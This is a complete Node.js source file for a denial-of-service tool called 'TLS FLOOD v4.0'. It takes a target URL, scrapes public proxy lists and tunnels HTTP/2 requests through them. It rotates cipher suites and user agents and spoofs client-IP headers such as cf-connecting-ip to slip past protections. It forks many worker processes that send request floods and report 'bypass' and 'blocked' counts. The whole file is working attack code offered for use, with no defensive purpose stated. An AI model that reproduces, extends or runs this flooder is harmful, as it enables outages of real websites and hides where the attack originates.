const net = require("net");
const http2 = require("http2");
const tls = require("tls");
const cluster = require("cluster");
const url = require("url");
const crypto = require("crypto");
const UserAgent = require('user-agents');
const fs = require("fs");
const path = require("path");
const os = require("os");
const axios = require("axios");

process.setMaxListeners(0);
require("events").EventEmitter.defaultMaxListeners = 0;
process.on('uncaughtException', () => {});
process.on('unhandledRejection', () => {});

if (process.argv.length < 4) {
    console.log(`
╔══════════════════════════════════════════════════════════════╗
║              TLS FLOOD v4.0 - RDP ULTIMATE EDITION          ║
╠══════════════════════════════════════════════════════════════╣
║ Usage: node tls.js [TARGET] [TIME] [THREADS]                ║
║ Example: node tls.js https://target.com 60 1000             ║
║         (auto scrape proxy from GitHub)                     ║
╚══════════════════════════════════════════════════════════════╝
`);
    process.exit();
}

const args = {
    target: process.argv[2],
    time: parseInt(process.argv[3]) || 60,
    threads: parseInt(process.argv[4]) || 500
};

const parsedTarget = url.parse(args.target);
const cpuCores = os.cpus().length;

let proxies = [];
let proxyIndex = 0;
let totalRequests = 0;
let successRequests = 0;
let bypassRequests = 0;
let blockedRequests = 0;
let errorRequests = 0;

const PROXY_SOURCES = [
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
    "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/jetkai/proxy-list/main/online-proxies/txt/proxies-http.txt",
    "https://raw.githubusercontent.com/roosterkid/openproxylist/main/HTTPS_RAW.txt",
    "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=all"
];

const TLS_CIPHERS = [
    "TLS_AES_256_GCM_SHA384",
    "TLS_AES_128_GCM_SHA256", 
    "TLS_CHACHA20_POLY1305_SHA256",
    "ECDHE-ECDSA-AES128-GCM-SHA256",
    "ECDHE-RSA-AES128-GCM-SHA256",
    "ECDHE-ECDSA-AES256-GCM-SHA384",
    "ECDHE-RSA-AES256-GCM-SHA384",
    "ECDHE-RSA-AES128-GCM-SHA256",
    "ECDHE-ECDSA-AES128-SHA256",
    "ECDHE-RSA-AES128-SHA256"
];

const CIPHER_SUITES = [
    "HIGH:!aNULL:!eNULL:!EXPORT:!DES:!RC4:!MD5:!PSK:!SRP:!CAMELLIA",
    "ECDHE-RSA-AES256-GCM-SHA384:ECDHE-ECDSA-AES256-GCM-SHA384",
    "ECDHE-RSA-AES128-GCM-SHA256:ECDHE-ECDSA-AES128-GCM-SHA256",
    "ECDHE-RSA-AES256-SHA384:ECDHE-ECDSA-AES256-SHA384",
    "ECDHE-RSA-AES128-SHA256:ECDHE-ECDSA-AES128-SHA256"
];

const USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36 Edg/130.0.0.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
];

const JA3_FINGERPRINTS = [
    "771,4865-4866-4867-49195-49199-49196-49200-52393-52392-49171-49172-156-157-47-53,0-23-65281-10-11-35-16-5-13-18-51-45-43-27-17513,29-23-24,0",
    "771,4865-4866-4867-49195-49199-49196-49200-52393-52392-49171-49172-156-157-47-53,0-23-65281-10-11-35-16-5-13-18-51-45-43-27-17513-25751,29-23-24,0",
    "771,4865-4867-4866-49195-49199-52393-52392-49196-49200-49171-49172-156-157-47-53,0-23-65281-10-11-35-16-5-34-51-43-13-45-28-65037,29-23-24-25-256-257,0"
];

function randomElement(arr) {
    return arr[Math.floor(Math.random() * arr.length)];
}

function getRandomUA() {
    return randomElement(USER_AGENTS);
}

function getRandomCipher() {
    return randomElement(CIPHER_SUITES) + ":" + randomElement(TLS_CIPHERS);
}

function getRandomJA3() {
    return randomElement(JA3_FINGERPRINTS);
}

function generateHeaders(host, path) {
    const ua = getRandomUA();
    const proxy = proxies.length ? randomElement(proxies).split(':')[0] : '127.0.0.1';
    return {
        ':method': 'GET',
        ':path': path + '?' + crypto.randomBytes(16).toString('hex') + '&t=' + Date.now(),
        ':scheme': 'https',
        ':authority': host,
        'user-agent': ua,
        'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
        'accept-language': 'en-US,en;q=0.9,id;q=0.8',
        'accept-encoding': 'gzip, deflate, br',
        'cache-control': 'no-cache, no-store',
        'pragma': 'no-cache',
        'referer': `https://${host}/`,
        'sec-ch-ua': '"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
        'sec-fetch-dest': 'document',
        'sec-fetch-mode': 'navigate',
        'sec-fetch-site': 'same-origin',
        'sec-fetch-user': '?1',
        'upgrade-insecure-requests': '1',
        'x-forwarded-for': proxy,
        'x-real-ip': proxy,
        'cf-connecting-ip': proxy,
        'true-client-ip': proxy,
        'x-originating-ip': proxy,
        'x-client-ip': proxy,
        'x-remote-ip': proxy,
        'x-remote-addr': proxy,
        'connection': 'keep-alive'
    };
}

async function fetchProxies() {
    console.log('[+] Fetching proxies from GitHub...');
    const proxySet = new Set();
    for (const source of PROXY_SOURCES) {
        try {
            const res = await axios.get(source, { timeout: 10000 });
            const lines = res.data.split('\n');
            for (const line of lines) {
                let proxy = line.trim();
                if (proxy && proxy.includes(':') && !proxy.startsWith('#')) {
                    proxy = proxy.replace(/^https?:\/\//, '');
                    proxySet.add(proxy);
                }
            }
        } catch(e) {}
    }
    proxies = Array.from(proxySet);
    console.log(`[+] Loaded ${proxies.length} proxies`);
    return proxies;
}

class NetSocket {
    HTTP(options, callback) {
        const addr = options.address.split(':');
        const host = addr[0];
        const payload = `CONNECT ${options.address}:443 HTTP/1.1\r\nHost: ${options.address}:443\r\nConnection: Keep-Alive\r\n\r\n`;
        const buffer = Buffer.from(payload);

        const connection = net.connect({
            host: options.host,
            port: options.port
        });

        connection.setTimeout(options.timeout * 1000);
        connection.setKeepAlive(true, 30000);

        connection.on('connect', () => {
            connection.write(buffer);
        });

        connection.on('data', chunk => {
            const response = chunk.toString('utf-8');
            if (response.includes('HTTP/1.1 200') || response.includes('Connection established')) {
                return callback(connection, null);
            }
            connection.destroy();
            return callback(null, 'Invalid proxy response');
        });

        connection.on('timeout', () => {
            connection.destroy();
            return callback(null, 'Timeout');
        });

        connection.on('error', error => {
            connection.destroy();
            return callback(null, error.toString());
        });
    }
}

const Socket = new NetSocket();

function runFlooder() {
    if (proxies.length === 0) return;
    
    const proxy = randomElement(proxies);
    const proxyParts = proxy.split(':');
    if (proxyParts.length < 2) return;

    const proxyOptions = {
        host: proxyParts[0],
        port: parseInt(proxyParts[1]) || 8080,
        address: parsedTarget.host + ':443',
        timeout: 5
    };

    Socket.HTTP(proxyOptions, (connection, error) => {
        if (error || !connection) {
            errorRequests++;
            return;
        }

        connection.setKeepAlive(true, 60000);

        const tlsOptions = {
            ALPNProtocols: ['h2', 'http/1.1'],
            ciphers: getRandomCipher(),
            honorCipherOrder: true,
            rejectUnauthorized: false,
            socket: connection,
            servername: parsedTarget.host,
            secureOptions: crypto.constants.SSL_OP_NO_SSLv2 | crypto.constants.SSL_OP_NO_SSLv3,
            ecdhCurve: 'X25519:P-256:P-384',
            minVersion: 'TLSv1.2',
            maxVersion: 'TLSv1.3'
        };

        const tlsConn = tls.connect(443, parsedTarget.host, tlsOptions);
        tlsConn.setKeepAlive(true, 60000);

        const client = http2.connect(`https://${parsedTarget.host}`, {
            createConnection: () => tlsConn,
            settings: {
                headerTableSize: 65536,
                maxConcurrentStreams: 2000,
                initialWindowSize: 6291456,
                maxHeaderListSize: 262144,
                enablePush: false
            },
            maxSessionMemory: 64000
        });

        client.on('connect', () => {
            const headers = generateHeaders(parsedTarget.host, parsedTarget.path || '/');
            
            for (let i = 0; i < 20; i++) {
                try {
                    const request = client.request(headers);
                    request.on('response', (response) => {
                        const status = response[':status'] || 0;
                        if (status === 200) {
                            successRequests++;
                            bypassRequests++;
                        } else if (status === 403 || status === 503 || status === 429) {
                            blockedRequests++;
                        } else {
                            successRequests++;
                        }
                        request.close();
                        request.destroy();
                    });
                    request.on('error', () => {
                        errorRequests++;
                    });
                    request.end();
                    totalRequests++;
                } catch(e) {
                    errorRequests++;
                }
            }
        });

        client.on('error', () => {
            client.destroy();
            connection.destroy();
        });

        client.on('close', () => {
            client.destroy();
            connection.destroy();
        });

        setTimeout(() => {
            client.destroy();
            connection.destroy();
        }, 5000);
    });
}

function statsReporter() {
    console.clear();
    console.log(`
╔══════════════════════════════════════════════════════════════╗
║              TLS FLOOD v4.0 - RDP ULTIMATE EDITION          ║
╠══════════════════════════════════════════════════════════════╣
║ Target: ${parsedTarget.host}
║ Time: ${args.time}s | Threads: ${args.threads}
║ Proxies: ${proxies.length} | CPU: ${cpuCores}
╠══════════════════════════════════════════════════════════════╣
║ Total: ${totalRequests} | OK: ${successRequests}
║ Bypass: ${bypassRequests} | Blocked: ${blockedRequests}
║ Error: ${errorRequests}
╚══════════════════════════════════════════════════════════════╝
`);
}

if (cluster.isMaster) {
    (async () => {
        await fetchProxies();
        
        if (proxies.length === 0) {
            console.log('[!] No proxies found. Using direct connection.');
            proxies = ['127.0.0.1:8080'];
        }

        console.log(`\n[+] Starting attack on ${parsedTarget.host}`);
        console.log(`[+] Duration: ${args.time}s | Threads: ${args.threads}\n`);

        for (let i = 0; i < args.threads; i++) {
            cluster.fork();
        }

        const statsInterval = setInterval(statsReporter, 2000);

        setTimeout(() => {
            clearInterval(statsInterval);
            console.log('\n[+] Attack finished!');
            statsReporter();
            process.exit(0);
        }, args.time * 1000);
    })();
} else {
    console.log(`[Worker ${process.pid}] Started`);

    const interval = setInterval(() => {
        for (let i = 0; i < 5; i++) {
            runFlooder();
        }
    }, 100);

    setTimeout(() => {
        clearInterval(interval);
        process.exit(0);
    }, args.time * 1000);
}
